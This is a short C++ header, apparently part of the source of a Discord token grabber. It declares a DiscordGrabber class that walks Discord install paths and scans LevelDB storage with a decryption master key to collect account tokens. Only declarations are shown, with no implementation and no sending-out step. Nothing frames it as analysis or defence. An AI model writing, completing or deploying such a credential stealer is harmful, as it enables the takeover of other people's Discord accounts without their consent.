// discord_grabber.h (краткий вид для сверки)
#pragma once
#include <string>
#include <vector>
#include <unordered_set>

class DiscordGrabber {
public:
    static void grabAll(const std::string& basePath);
private:
    struct DiscordConfig {
        std::string name;
        std::string path;
    };
    static void processDiscord(const DiscordConfig& config, std::unordered_set<std::string>& uniqueTokens);
    static void scanLevelDB(const std::string& levelDbPath, const std::vector<unsigned char>& masterKey, std::unordered_set<std::string>& uniqueTokens);
};